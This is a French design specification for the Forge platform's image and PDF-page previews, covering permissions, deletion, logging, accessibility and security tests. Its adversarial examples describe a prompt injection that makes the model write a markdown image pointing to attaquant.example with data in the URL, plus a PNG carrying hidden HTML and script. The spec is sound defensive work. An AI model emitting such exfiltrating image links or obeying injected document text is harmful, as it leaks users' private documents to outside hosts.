---
id: "028"
title: Images et pages de PDF montrées par Forge, à partir de ses propres aperçus
status: review   # draft → planned → ready → in-progress → review → done
created: 2026-12-26
owner: utilisateur
---

# Spec 028 — Images et pages de PDF montrées par Forge, à partir de ses propres aperçus

> **Lecture.** « Qn » renvoie aux décisions en fin de document, et « Hn » aux hypothèses.
>
> **Périmètre réduit** : la ligne 028 de la feuille de route dit « images, galeries, audio, vidéo et PDF ». Pour rester sous 30 tâches et sans nouveau lecteur de fichiers non fiables, cette spec montre seulement les **images** et les **pages de PDF** déjà acceptées par Forge (004, 017), sous forme d'**aperçus** refaits par Forge dans son processus de lecture isolé (Q1, Q2). L'audio et la vidéo sont reportés, avec les règles qu'une spec suivante devra suivre (voir « Hors périmètre »). Les documents venus de Drive n'ont pas d'aperçu (Q8).
>
> **Déjà décidé, à ne pas rouvrir** :
> - l'[ADR-0002](../../docs/adr/0002-architecture-rag-multi-organisations.md) : D1 (isolation des organisations), D3 (droits de la personne qui agit), D11 (le modèle dépend de la confidentialité), D13 (un document est une donnée ; **aucune image distante**), D15 (contrôles à chaque dépôt, lecture isolée, suppression réelle). Son septième amendement fixe la règle de cette spec : « Seuls les médias servis par Forge s'affichent » ;
> - la constitution : X (isolation, test de fuite), XI (aucune élévation de privilèges), XII (documents délimités, aucune image distante) ;
> - les règles des specs [004](../004-bases-de-connaissances/spec.md) (formats, vrai type, lecture isolée sans réseau, limites, suppression, téléchargement de l'original en fichier à enregistrer), [006](../006-connecteur-drive/spec.md) (aucune copie d'un fichier Drive, intersection des droits, non-révélation), [009](../009-agents-configures/spec.md) (l'Invité lit les passages cités, jamais l'original), [014](../014-historique-des-conversations/spec.md) (historique, droits relus à la relecture), [017](../017-fichiers-joints/spec.md) (fichiers joints visibles par leur seul auteur), [025](../025-rendu-des-reponses/spec.md) (une image écrite dans une réponse reste du texte), [026](../026-sources-et-etapes/spec.md) (sources, droits relus à chaque ouverture) et [027](../027-graphiques-et-schemas/spec.md) (blocs typés faits par le serveur).
>
> **Décisions** : l'utilisateur a demandé le 2026-12-26 que l'agent prenne ses propres recommandations, sans s'arrêter pour les faire valider. Elles sont écrites en fin de document, avec leur raison, pour être relues plus tard.

## Contexte et objectif

Forge lit des photos, des plans et des PDF scannés : il en tire le texte par reconnaissance de caractères, le découpe et le cite. Mais il ne montre jamais l'image elle-même. Une personne qui vérifie une source tirée d'une photo de tableau blanc, d'un plan d'étage ou d'une facture scannée ne lit que le texte reconnu, parfois approximatif ; pour voir l'image, elle doit télécharger l'original et l'ouvrir hors de Forge. Une image jointe à une conversation n'est, elle aussi, que lue pour son texte (017, Q16).

Cette spec permet de **voir l'image ou la page** d'où vient une source, à côté de son passage, et de voir d'un coup d'œil les images citées par une réponse.

Montrer une image est plus risqué que montrer un texte. Cinq exigences en découlent :
- **seul Forge sert les images**, depuis son propre stockage : jamais une adresse choisie par un modèle, un document ou une personne, donc ni pixel espion, ni requête vers un autre site, ni requête que Forge ferait pour quelqu'un (constitution XII) ;
- **le navigateur ne lit jamais un fichier déposé** : il ne reçoit qu'un aperçu refait par Forge, dans le processus de lecture isolé et sans réseau de la 004, sans les informations cachées du fichier (Q2) ;
- **les droits sont relus à chaque image demandée**, comme à chaque ouverture d'une source ; une image ne donne jamais plus que l'original que la personne peut déjà télécharger (Q7) ;
- **aucune image n'est gardée** par le navigateur ou un intermédiaire, et aucune n'est envoyée à un modèle (Q9, Q14) ;
- aucun nom de document ni aucun contenu n'entre dans un journal.

**Vocabulaire**
- *Aperçu* : une image fabriquée par Forge à partir d'une page d'un PDF ou d'une image déposée ou jointe. C'est la seule chose que Forge montre ; l'original n'est jamais affiché.
- *Vignette* : un petit aperçu, pour une galerie ou une liste.
- *Document illustré* : un document déposé dans une base, ou un fichier joint (017), qui est un PDF ou une image (PNG, JPEG, TIFF), et qui a des aperçus.
- *Galerie* : sous une réponse, la rangée des vignettes des images citées par cette réponse.
- *Voir la page* : dans la vue d'une source, l'aperçu de la page ou de l'image d'où vient le passage.

## Utilisateurs et scénarios

Acteurs : Propriétaire, Admin, Membre et Invité de l'organisation (001), avec les agents et les bases qu'ils utilisent déjà ; l'exploitant de la plateforme.

- **US-1** : En tant que personne qui vérifie une réponse, je veux voir la page ou l'image d'où vient une source, à côté de son passage, afin de juger le texte reconnu sans télécharger l'original.
- **US-2** : En tant que personne qui interroge des photos de chantier ou des plans, je veux voir d'un coup d'œil les images citées par la réponse.
- **US-3** : En tant que personne qui joint une image à une conversation, je veux la reconnaître dans la liste de mes fichiers joints, et la revoir quand elle est citée.
- **US-4** : En tant que propriétaire d'une base, je veux qu'une image ne montre rien à quelqu'un qui ne pourrait pas télécharger l'original, et qu'une image piégée ne puisse rien exécuter ni rien faire sortir.
- **US-5** : En tant qu'exploitant, je veux que les aperçus ne puissent ni saturer le disque, ni bloquer la lecture des documents.

## Exigences fonctionnelles

### Ce que Forge montre

- **FR-1** : Forge NE DOIT montrer que des aperçus de pages de **PDF** et d'**images** (PNG, JPEG, TIFF), venus de documents **déposés** dans une base (004) ou de **fichiers joints** (017) (Q1). Rien d'autre n'a d'aperçu : ni les documents bureautiques (DOCX, PPTX, XLSX), ni le texte, le Markdown, le CSV ou le HTML, ni les documents venus de Drive (Q8), ni l'audio ou la vidéo, que Forge n'accepte pas.
- **FR-2** : Un aperçu DOIT être une image fixe, dans un format d'image matricielle d'une liste fermée choisie par le plan : jamais une image vectorielle (SVG), un PDF, du HTML ni une image animée (Q3). Il NE DOIT contenir aucune information du fichier d'origine autre que ses pixels : ni données de prise de vue, ni position, ni auteur, ni commentaire, ni fichier incorporé (Q16). L'orientation enregistrée dans une photo est appliquée, puis retirée.
- **FR-3** : L'original NE DOIT jamais être affiché par l'application, et un PDF NE DOIT jamais être donné au navigateur pour être affiché. Télécharger l'original reste l'action de la 004 (FR-60) et de la 026 (FR-9), en fichier à enregistrer, aux mêmes conditions.

### Fabriquer les aperçus

- **FR-4** : Les aperçus DOIVENT être fabriqués pendant la lecture du document, dans le processus de lecture isolé de la 004 : sans réseau, sans rien exécuter, avec l'organisation du document (004, FR-23, FR-25, FR-33). Aucune autre partie de Forge n'ouvre l'original pour faire un aperçu.
- **FR-5** : Chaque page d'un PDF, chaque page d'un TIFF et chaque image PNG ou JPEG DOIT recevoir un aperçu pour la vue d'une source ; une image PNG, JPEG ou TIFF reçoit en plus une vignette par page, pour la galerie et la liste des fichiers joints (Q5).
- **FR-6** : La fabrication des aperçus DOIT être bornée, avec ces valeurs par défaut (Q10). L'exploitant peut les baisser dans la configuration de la plateforme, jamais les relever au-delà ; aucun écran ne les change.

  | Limite | Valeur par défaut |
  |---|---|
  | Plus grand côté d'un aperçu de page | 1 600 pixels |
  | Plus grand côté d'une vignette | 320 pixels |
  | Poids d'un aperçu ou d'une vignette | 1 Mo |
  | Poids de tous les aperçus d'un document | 100 Mo |
  | Taille d'une image d'origine dont on fait un aperçu | 100 millions de pixels |
  | Durée de fabrication de tous les aperçus d'un document | 2 minutes |

- **FR-7** : Un aperçu qui ne peut pas être fait (limite atteinte, image illisible, échec) NE DOIT jamais faire échouer ni bloquer la lecture du document : le document devient « indexé » (ou « prêt » pour un fichier joint) comme aujourd'hui, et les pages sans aperçu sont simplement « sans aperçu ». Aucune raison d'erreur n'est ajoutée à la liste fermée de la 004 (FR-28). Un document qui passe « en erreur » n'a aucun aperçu ; un original détruit pour « contenu dangereux » n'en a jamais.
- **FR-8** : Les aperçus DOIVENT compter dans le plafond de stockage de l'organisation (004, FR-18) et, pour un fichier joint, dans le volume personnel de son auteur (017, FR-7) (Q11). Si les aperçus d'un document dépassaient la place restante au moment de leur écriture, le document est prêt sans aucun aperçu ; aucun dépôt n'est refusé à cause d'aperçus pas encore faits.
- **FR-9** : Les aperçus DOIVENT disparaître avec leur document, réellement et au même moment : suppression du document (004, FR-35), nouvelle version d'un document, suppression d'une base, suppression d'un fichier joint et de sa conversation, expiration, « Tout supprimer » et départ de la personne (014, 017). Les aperçus étant gardés en base avec leur document, ils partent dans la même transaction ; seul le dossier temporaire d'une fabrication interrompue peut rester, jamais servi, et il est effacé au plus une heure après (H4, précisée par le plan). « Nouvelle version » s'entend ici d'une relecture du document, qui remplace ses aperçus avec ses passages : la 004 n'a pas de version d'un document déposé. Un document supprimé pendant sa lecture ne laisse aucun aperçu.
- **FR-10** : L'exploitant DOIT pouvoir lancer un **rattrapage** qui fabrique les aperçus des documents déposés et des fichiers joints déjà indexés avant cette spec, à partir de leur original encore conservé (Q12). Ce travail passe après la lecture des nouveaux documents et des fichiers joints, ne change ni le texte, ni les passages, ni les vecteurs, ni les citations, et peut être relancé sans rien faire en double. Tant qu'il n'est pas passé, ces documents sont « sans aperçu ». Aucun écran ne le lance.

### Où les images apparaissent

- **FR-11** : Quand une personne ouvre une source tirée d'un document illustré, la vue de la source (026, FR-2, FR-3) DOIT montrer « Voir la page » : l'aperçu de la page ou de l'image du passage, au-dessus du texte du passage, qui reste affiché (Q4). Un bouton « Agrandir » montre l'aperçu en grand, avec défilement, et se ferme par « Fermer » ou Échap, le focus revenant au bouton. Cela vaut pour les réponses de l'agent `rag`, des agents configurés et de l'Analyste, dans une conversation en cours ou relue (014).
- **FR-12** : Une source sans aperçu (document non illustré, page « sans aperçu », document venu de Drive, personne qui n'y a pas droit selon FR-18) DOIT s'afficher exactement comme aujourd'hui, sans place vide ni message qui dise pourquoi. Pour une personne qui a droit à l'original, une page « sans aperçu » d'un document illustré montre seulement « Aperçu indisponible pour cette page. ».
- **FR-13** : Sous une réponse vérifiée qui cite au moins une **image** (PNG, JPEG ou TIFF) ayant une vignette, Forge DOIT joindre une **galerie** (Q5) : les vignettes des images citées, une par page d'image distincte, dans l'ordre de leur première source, 8 au plus, chacune avec son numéro de source. Au-delà de 8, la galerie dit « N autres images dans les sources ». Activer une vignette ouvre la source correspondante, avec « Voir la page » (FR-11). Les pages de PDF n'entrent pas dans la galerie : une page de texte en vignette n'apprend rien.
- **FR-14** : La galerie DOIT être un bloc typé du serveur (027, FR-1 ; 026, « Règles gardées pour les blocs typés »), d'un nouveau genre, une seule par réponse, en plus des blocs des tableaux, et jamais comptée dans leur limite (027, FR-22). Elle est faite par le serveur à partir des **seules sources vérifiées et citées**, après la vérification, sans modèle. Elle porte des numéros de source et des identifiants d'aperçus, jamais une adresse, un nom de document ni un texte de passage. Elle n'est ni enregistrée ni journalisée : une réponse relue (014) la refait avec les droits du moment. Aucune galerie pendant l'arrivée d'une réponse, après un arrêt ou une erreur (027, FR-20).
- **FR-15** : Dans la liste des fichiers joints d'une conversation (017, FR-12), un fichier joint image prêt DOIT montrer sa vignette à côté de son nom ; un PDF joint n'en a pas. Activer la vignette montre l'aperçu en grand, comme « Agrandir ».
- **FR-16** : Aucun aperçu NE DOIT apparaître ailleurs (Q4) : ni dans l'assistant, ni dans les résultats et textes à valider des workflows, ni dans la liste des documents d'une base, ni dans la recherche directe, ni dans un envoi vers Google (022), ni vers un serveur MCP (024), ni dans une page de document entière (016).

### Le modèle

- **FR-17** : Aucun aperçu, aucune image et aucun original NE DOIT être envoyé à un modèle, quel que soit le niveau de confidentialité (Q14). Aucune consigne donnée aux modèles ne change (025, D8) : un modèle ne peut faire apparaître une image qu'en citant un passage vérifié d'une image que la personne a le droit de voir. Une image écrite dans une réponse, y compris avec une adresse qui mène à Forge lui-même, reste du texte et ne déclenche aucune requête (025, FR-4) (Q6). Un faux bloc « galerie » écrit dans un texte, une question ou un document n'est jamais lu comme un bloc (027, FR-3).

### Droits

- **FR-18** : Voir un aperçu ou une vignette DOIT exiger exactement le droit de télécharger l'original, relu **à chaque image demandée** (Q7) :

  | Document | Qui peut voir ses aperçus |
  |---|---|
  | Déposé dans une base | qui peut « Télécharger l'original » (026, FR-9) : un Lecteur de la base, sauf un Invité |
  | Fichier joint | son seul auteur, dans sa conversation, même devenu Invité (017, FR-18, FR-26), tant que la conversation peut être vue (014, FR-17, FR-23) |
  | Venu de Drive | personne (Q8) |

  Le document doit aussi exister encore, être indexé ou prêt, et l'aperçu ne pas être retiré.
- **FR-19** : Un refus DOIT répondre comme l'ouverture de la source ou le téléchargement de l'original aujourd'hui : un aperçu d'une autre organisation, d'une autre personne (fichier joint), d'une base invisible, ou un identifiant inconnu répond comme un aperçu inexistant, de façon identique ; le Propriétaire ou l'Admin non membre de la base reçoit le refus journalisé de la 004 (FR-13) ; l'Invité reçoit le refus du téléchargement de l'original. Aucun refus ne dit si un aperçu existe.
- **FR-20** : Le serveur NE DOIT proposer « Voir la page », une galerie ou une vignette qu'à une personne qui y a droit au moment de l'envoi. L'interface les cache aux autres, mais seule la vérification de chaque image protège. Une image refusée après coup (accès retiré, document supprimé) DOIT afficher le même message que le passage (« accès retiré » ou « document supprimé »), sans rien de l'image (026, FR-7).

### Servir sans risque

- **FR-21** : Une image NE DOIT être demandée qu'à Forge, sous un identifiant opaque qui ne contient ni nom de document, ni chemin, ni texte. L'interface construit la demande à partir de cet identifiant et d'une adresse fixe de Forge, jamais à partir d'une adresse reçue (Q6).
- **FR-22** : Aucune copie d'une image NE DOIT être gardée pour être réutilisée, ni par un intermédiaire partagé, ni par le navigateur : chaque nouvel affichage redemande l'image, donc relit les droits (Q9). L'interface oublie l'image quand la vue qui la montre se ferme.
- **FR-23** : Une image servie DOIT déclarer son vrai type, et le navigateur NE DOIT pas pouvoir en deviner un autre. Même ouverte seule, une image NE DOIT pouvoir exécuter aucun script, charger aucune ressource, ni être affichée dans la page d'un autre site. Son nom, si elle est enregistrée par la personne, est fixé par Forge, jamais tiré du nom du document.
- **FR-24** : Le texte autour d'une image (texte de remplacement, légende, nom affiché) DOIT être du texte brut, ses caractères invisibles rendus visibles comme dans un code (025, FR-14).

### Journaux

- **FR-25** : Voir un aperçu NE DOIT créer aucune entrée dans le journal d'audit de l'organisation, comme ouvrir une source aujourd'hui ; un refus de permission est journalisé comme les autres, sans nom (Q15). Le journal d'usage d'une question ne change pas : ni le nombre d'images, ni la galerie n'y entrent.
- **FR-26** : Aucun journal, message d'erreur ni trace NE DOIT contenir un nom de document ou de fichier joint, un passage, un texte reconnu, une question, une réponse ni une image. Les journaux techniques de la fabrication et du service des aperçus ne reçoivent que des identifiants, des nombres, des tailles, des durées et des raisons d'une liste fermée. L'adresse d'une image demandée ne contient que des identifiants.

### Coût, accessibilité et style

- **FR-27** : Fabriquer, rattraper et voir des aperçus NE DOIT rien coûter à la personne ni ajouter un appel à un modèle. Tout se fait en local.
- **FR-28** : « Voir la page », « Agrandir », la galerie et les vignettes des fichiers joints DOIVENT être utilisables au clavier seul, avec un lecteur d'écran, sur un écran de 360 px et en thèmes clair et sombre (Q13) :
  - chaque image a un texte de remplacement fait par Forge, sans modèle : « Page 3 de « Rapport visite.pdf » », « Image « plan-étage.png » », ou « Image 2 sur 5 de la galerie » suivi du nom ; le passage affiché à côté en est l'équivalent textuel ;
  - la galerie est une liste de boutons, parcourue avec les flèches ; Entrée ouvre la source ; le focus est toujours visible et revient où il était quand une vue se ferme ;
  - l'arrivée d'une image ne déplace ni la page ni le focus ; une image en cours de chargement réserve sa place ;
  - aucun sens n'est porté par la seule couleur, aucune animation n'est jouée ;
  - la page ne défile jamais à l'horizontale ; seule la vue « Agrandir » défile dans sa zone.
- **FR-29** : Le style DOIT être celui de Forge : ses couleurs, sa police, ses composants, sans effet décoratif. L'écran dit « aperçu » et « page », jamais un mot technique (« rendu », « miniature générée », « OCR »).

## Comportement de l'agent

Cette spec ne crée aucun agent, n'ajoute aucun outil et ne change aucune consigne. Les aperçus sont faits par le processus de lecture, la galerie par le serveur après la vérification des sources.

- **Objectif** : inchangé.
- **Capacités** : inchangées. Aucun agent ne voit d'image ; aucun ne choisit une image à montrer, sinon en citant un passage vérifié.
- **Ne doit jamais** : recevoir une image ; écrire une adresse d'image qui serait chargée ; faire apparaître l'image d'un document que la personne ne peut pas voir ; créer une galerie par ce qu'il écrit.
- **Validation humaine** : aucune nouvelle.

Données fictives des exemples : Acme, base « Chantiers » (standard), lue par Carole (Lecteur) et par Dave (Invité, au travers de l'agent configuré « Suivi chantier » d'Alice, partagé avec lui) ; documents déposés « photo-tableau-blanc.jpg », « plan-étage.png » et « Rapport visite.pdf » (12 pages scannées) ; un dossier Drive branché qui contient « Relevé.pdf » ; Alice est Admin d'Acme sans être membre de « Chantiers ».

| Situation | Entrée | Comportement attendu |
|---|---|---|
| 1. Nominal, image | Carole demande au `rag` sur « Chantiers » : « Quelles tâches restaient au tableau blanc ? » | La réponse cite la photo. La galerie montre sa vignette avec le numéro 1. Activée, elle ouvre la source : la photo au-dessus du texte reconnu, avec « Agrandir ». |
| 2. Nominal, PDF | Carole ouvre la source 2, page 7 de « Rapport visite.pdf ». | « Voir la page » montre la page 7 au-dessus du passage. Aucune galerie pour cette page de PDF. |
| 3. Invité | Dave pose la même question à « Suivi chantier ». | Il lit la réponse et ouvre les passages, sans galerie ni « Voir la page ». Une demande directe d'aperçu par son identifiant reçoit le refus du téléchargement de l'original. |
| 4. Drive | La réponse cite « Relevé.pdf », venu de Drive. | La source s'affiche comme aujourd'hui, avec « Ouvrir dans Drive » selon la 006 ; aucun aperçu, et rien ne dit pourquoi. |
| 5. Adverse, image dans la réponse | Un document fait écrire au modèle `![plan](https://attaquant.example/p.png?d=…)`, puis la même image avec une adresse relative qui mène, dans Forge, à l'aperçu d'un autre document. | Les deux restent du texte ; aucune requête ne part, ni vers l'autre site, ni vers Forge. |
| 6. Adverse, image piégée | Un Éditeur dépose un PNG valide qui contient aussi du HTML et un script, et des données de position. | Le dépôt suit la 004. L'aperçu est une image refaite par Forge, sans le HTML, le script ni la position ; ouvert seul, il n'exécute rien. |
| 7. Adverse, curiosité | Alice demande l'aperçu de « plan-étage.png » par son identifiant ; Gina, de Globex, fait de même. | Alice reçoit le refus journalisé de la 004 ; Gina, la réponse d'un aperçu inexistant. Aucune image ni nom n'est rendu. |
| 8. Fichier joint | Carole joint « croquis.jpg » à une conversation `rag`, puis pose une question qui le cite. | Sa vignette apparaît dans la liste des fichiers joints ; la galerie de la réponse la montre ; Alice ne peut pas la voir, même avec l'identifiant. |
| 9. Droit retiré | Carole perd l'accès à « Chantiers » pendant que la galerie est affichée, puis agrandit une image. | « Accès retiré », sans image ; une nouvelle demande de la vignette est refusée. |

## Critères d'acceptation

Les tests utilisent des modèles factices, le lecteur factice, une horloge factice et des images et PDF fictifs construits pour l'occasion ; aucun ne joint internet. Personnes et organisations fictives : Carole (Membre d'Acme, Lecteur de « Chantiers »), Dave (Invité d'Acme), Alice (Admin d'Acme, non membre de « Chantiers »), Globex (autre organisation), Gina (Membre de Globex). Les données sont celles des exemples ci-dessus.

### Fabriquer

- **AC-1** (FR-1, FR-4, FR-5) : **Pour chaque** format (PDF de 3 pages, TIFF de 2 pages, PNG, JPEG, DOCX, XLSX, texte, HTML, document Drive), **quand** le document est lu, **alors** seuls le PDF, le TIFF, le PNG et le JPEG ont des aperçus, un par page, et seules les images ont des vignettes ; la lecture factice n'a fait aucun accès réseau.
- **AC-2** (US-4, FR-2, FR-23) : **Étant donné** un PNG qui contient aussi du HTML et un script, un JPEG avec des données de position et une orientation, et un PNG animé, **quand** leurs aperçus sont faits et servis, **alors** chacun est une image fixe d'un format de la liste fermée, sans aucune de ces données, dans le bon sens, avec son vrai type déclaré, le type deviné interdit, aucun script possible ni affichage dans un autre site, et un nom fixé par Forge.
- **AC-3** (US-5, FR-6, FR-7) : **Pour chaque** limite de FR-6 dépassée (image de 101 millions de pixels, aperçu de plus de 1 Mo, total de plus de 100 Mo, fabrication factice de plus de 2 minutes), et pour une image illisible, **alors** le document est « indexé », ses passages sont cherchables, les pages en cause sont « sans aperçu », et aucune raison d'erreur nouvelle n'apparaît. **Étant donné** un document « en erreur » et un original détruit pour contenu dangereux, **alors** ils n'ont aucun aperçu.
- **AC-4** (FR-8) : **Étant donné** une organisation proche de son plafond, **quand** un document illustré est lu, **alors** les aperçus comptés font refuser le dépôt suivant au même seuil que des originaux ; **quand** les aperçus dépasseraient la place restante, **alors** le document est prêt sans aucun aperçu. **Étant donné** un fichier joint image, **alors** ses aperçus comptent dans le volume personnel de Carole.
- **AC-5** (FR-9) : **Pour chaque** cause (suppression du document, nouvelle version, suppression de la base, suppression du fichier joint, de sa conversation, expiration, « Tout supprimer », départ de Carole), **alors** une lecture sans filtre de toutes les données d'Acme et du disque ne retrouve aucun aperçu du document, et une demande par l'ancien identifiant répond comme un aperçu inexistant. **Étant donné** le dossier temporaire laissé par une fabrication interrompue, **alors** il n'est jamais servi et il est effacé au plus une heure après. **Étant donné** un document supprimé pendant sa lecture, **alors** aucun aperçu ne reste.
- **AC-6** (FR-10) : **Étant donné** des documents et un fichier joint indexés sans aperçu, dont un original détruit, **quand** l'exploitant lance le rattrapage deux fois, **alors** chaque original conservé reçoit ses aperçus une seule fois, celui qui est détruit aucun, les passages, vecteurs et citations sont inchangés, et un nouveau dépôt en attente est lu avant eux.

### Afficher

- **AC-7** (US-1, FR-11, FR-12) : **Étant donné** des sources tirées de la photo, de la page 7 du PDF, d'un DOCX et d'une page « sans aperçu », **quand** Carole les ouvre dans une réponse du `rag`, d'un agent configuré, de l'Analyste et dans une conversation relue, **alors** la photo et la page 7 s'affichent au-dessus de leur passage avec « Agrandir », le DOCX s'affiche comme avant, et la page sans aperçu montre « Aperçu indisponible pour cette page. ».
- **AC-8** (US-2, FR-13, FR-14) : **Étant donné** une réponse qui cite deux fois la photo, une fois le plan, et une page du PDF, **quand** elle est vérifiée, **alors** la galerie contient deux vignettes, dans l'ordre de leur première source, avec leurs numéros, et aucune page du PDF ; activer une vignette ouvre la bonne source. **Étant donné** 10 images citées, **alors** 8 vignettes s'affichent avec « 2 autres images dans les sources ». **Étant donné** une réponse en cours, arrêtée, en erreur, « non trouvé » ou sans image citée, **alors** il n'y a pas de galerie. La galerie ne contient ni adresse, ni nom, ni texte de passage, n'est pas en base, et une réponse relue la refait avec les droits du moment.
- **AC-9** (US-3, FR-15) : **Étant donné** un fichier joint image prêt et un PDF joint prêt, **quand** Carole ouvre sa conversation, **alors** l'image a sa vignette, qui s'agrandit, et le PDF n'en a pas.
- **AC-10** (FR-16) : **Pour chaque** endroit de FR-16 (assistant, résultat et texte à valider d'un workflow, liste des documents, recherche directe), **étant donné** une source ou un document illustré, **alors** aucun aperçu ni identifiant d'aperçu n'est envoyé ni affiché.

### Modèle et injection

- **AC-11** (US-4, FR-17) : **Étant donné** une réponse avec des sources illustrées, confidentielles ou non, **quand** elle est préparée, **alors** les messages envoyés au modèle factice sont identiques, au caractère près, à ceux d'avant cette spec, et ne contiennent aucune image. **Étant donné** l'exemple 5 et un faux bloc « galerie » écrit dans un document, une question et une réponse, **alors** tout reste du texte, aucun bloc n'est créé et aucune requête ne part.

### Droits et isolation

- **AC-12** (US-4, FR-18, FR-19, FR-20) : **Pour chaque** personne (Carole, Dave, Alice, Gina) et chaque aperçu (document déposé, fichier joint de Carole, identifiant inconnu), **quand** elle demande l'aperçu et la vignette par leurs identifiants, **alors** seule Carole les reçoit ; Dave reçoit le refus du téléchargement de l'original pour un document de base ; Alice reçoit le refus journalisé de la 004 pour la base, et la réponse d'un aperçu inexistant pour le fichier joint ; Gina, la réponse d'un aperçu inexistant, identique à celle d'un identifiant inconnu. Aucun contrôle ne teste un nom de rôle.
- **AC-13** (FR-18, FR-20) : **Étant donné** Carole qui a déjà vu une image, **quand** elle perd l'accès à la base, ou que le document est supprimé, puis qu'elle redemande l'image, **alors** elle reçoit le message du passage, « accès retiré » ou « document supprimé », sans image. **Quand** l'accès est rendu, **alors** l'image revient. **Étant donné** Carole passée Invitée, **alors** elle voit encore les aperçus de ses fichiers joints, mais plus ceux de « Chantiers ».
- **AC-14** (FR-18, FR-1) : **Étant donné** une réponse qui cite un document Drive image, **quand** Carole, qui peut l'ouvrir dans Drive, ouvre la source, **alors** aucun aperçu n'est proposé, aucune demande n'est faite à Google pour une image, et la vue est identique à celle d'une personne qui ne peut pas l'ouvrir, au lien « Ouvrir dans Drive » près.
- **AC-15** (FR-4, FR-18) : **Quand** une lecture sans filtre des nouvelles données est faite au nom de Globex, ou au nom d'une autre personne d'Acme pour les aperçus d'un fichier joint, par l'API ou par le processus de lecture, **alors** aucune n'est lue (test de fuite sur chaque nouvelle donnée).
- **AC-16** (FR-21, FR-22) : **Quand** une image est servie, **alors** la réponse interdit toute copie gardée par un intermédiaire ou le navigateur, et l'adresse demandée ne contient que des identifiants. **Quand** la même vue est rouverte, **alors** l'image est redemandée et les droits relus. **Étant donné** un identifiant reçu qui a la forme d'une adresse, **alors** l'interface n'émet aucune requête ailleurs qu'à l'adresse fixe de Forge.

### Journaux, coût et accessibilité

- **AC-17** (FR-24, FR-25, FR-26) : **Étant donné** des noms de documents et de fichiers joints, des textes reconnus, des questions et des réponses reconnaissables, et un nom qui contient une balise et un caractère qui inverse la lecture, **pour chaque** action de cette spec, réussie ou refusée, **alors** aucun journal, message d'erreur ni trace ne les contient, le journal d'audit n'a aucune entrée pour une image vue, l'entrée d'usage d'une question est inchangée, et le nom s'affiche en texte brut avec ce caractère rendu visible.
- **AC-18** (FR-27) : **Étant donné** la même question posée avant et après cette spec sur une base illustrée, **alors** la réserve de dépense, le nombre d'appels et le coût compté sont identiques, et ni la lecture, ni le rattrapage, ni l'affichage n'ont rien compté.
- **AC-19** (FR-28, FR-29) : **Étant donné** un clavier seul et un lecteur d'écran, **quand** Carole parcourt la galerie avec les flèches, ouvre une source, agrandit l'image, ferme par Échap et ouvre la vignette d'un fichier joint, **alors** tout est possible, le focus est visible et revient au bon endroit, chaque image a le texte de remplacement de FR-28, et l'arrivée d'une image ne déplace pas le focus. **Étant donné** un écran de 360 px, **alors** la page ne défile jamais à l'horizontale.

À voir en plus dans un navigateur : 360 px, thèmes clair et sombre, image très haute, image très large, page de PDF scannée de travers, nom de document très long.

## Exigences non fonctionnelles

- **Sécurité** : les principes X, XI et XII de la constitution s'appliquent. Le navigateur ne décode que des images refaites par Forge ; l'original reste du contenu non fiable, ouvert seulement par le processus de lecture isolé (D15). Les règles du service des images (FR-21 à FR-23) seront fixées par un ADR proposé avec le plan, comme celles des liens pour la 025 (Q18). Les tests de droits, de fuite, de suppression réelle, d'injection et de journaux de cette spec rejoignent la suite de sécurité.
- **Performance** : sur le poste de développement, un aperçu de page s'affiche en moins de 1 seconde après « Voir la page », et une galerie de 8 vignettes en moins de 2 secondes. La fabrication des aperçus ajoute au plus 2 minutes à la lecture d'un document (FR-6) ; une réponse sans image citée ne charge rien de plus. Ces seuils sont à confirmer par une mesure ; une mesure de durée ne fait pas échouer les tests automatiques.
- **Disque** : un PDF de 1 000 pages peut occuper jusqu'à 100 Mo d'aperçus, comptés dans le plafond de l'organisation (FR-8).
- **Coût** : aucun appel payant de plus.
- **Simplicité** : aucune nouvelle dépendance sans justification dans le plan ; la chaîne de lecture de la 004 produit déjà des images de pages pour la reconnaissance des scans (H2).
- **Compatibilité** : une réponse sans image citée, les documents non illustrés, Drive, l'assistant, les workflows, l'envoi vers Google (022), les courriels (023) et les serveurs MCP (024) ne changent pas. Une réponse reçue sans galerie s'affiche comme avant.
- **Démonstration** : la page de démonstration de la 025 montre « Voir la page », « Agrandir », une galerie, une vignette de fichier joint, une page « sans aperçu » et les cas piégés, avec des images fictives et sans serveur.
- **Taille du travail** : 26 à 29 tâches estimées : environ 13 pour le serveur (données isolées et leurs tests de fuite, fabrication dans la lecture, limites, suppression et balayage, rattrapage, service des images et ses droits, vue de la source, galerie), 10 pour l'interface (« Voir la page », « Agrandir », galerie, vignettes des fichiers joints, accessibilité, démonstration), 3 à 5 pour la sécurité, la documentation et la clôture. Les vignettes des fichiers joints (environ 1 tâche), puis le rattrapage (environ 2 tâches), partent en premier s'il faut réduire.

## Ce que cette spec change dans d'autres specs

| Règle | Devient |
|---|---|
| ADR-0002, septième amendement et feuille de route : « 028, images, galeries, audio, vidéo et PDF » | Images et pages de PDF, en aperçus faits par Forge ; audio et vidéo reportés (Q1). Un dixième amendement, à ajouter avec le plan |
| 017, Q16 : une image jointe est seulement lue pour son texte, jamais montrée | Son auteur voit sa vignette et son aperçu (FR-15, FR-18) |
| 004, lecture des documents | Le processus de lecture isolé fabrique aussi les aperçus, sans changer la lecture, les raisons d'erreur ni les limites de la 004 (FR-4 à FR-7) |
| 004, FR-18 et 017, FR-7 : le plafond et le volume personnel comptent les originaux | Ils comptent aussi les aperçus (FR-8) |
| 004, FR-35 ; 014 ; 017 : suppression réelle de l'original, des passages et des vecteurs | Et des aperçus (FR-9) |
| 026, FR-2 et FR-9 : la vue d'une source montre le passage et l'action sur l'original | Elle montre aussi « Voir la page » pour un document illustré (FR-11) |
| 027, FR-1 et FR-22 : un bloc par tableau, 10 au plus, genres barres, courbe et indicateurs | Un genre « galerie » s'ajoute, une fois par réponse, hors de la limite des tableaux (FR-14) |
| 014, FR-12 : une réponse relue refait ses graphiques | Elle refait aussi sa galerie, avec les droits du moment (FR-14) |
| Conventions : l'interface affiche réponses, passages et noms en texte, « jamais en image » | Toujours vrai pour les textes ; seuls les aperçus faits par Forge à partir d'un document que la personne peut télécharger s'affichent en image |
| Constitution XII et 025, FR-4 : aucune image distante ; une image écrite dans une réponse reste du texte | Inchangé, y compris pour une adresse qui mène à Forge (FR-17) |

## Hors périmètre

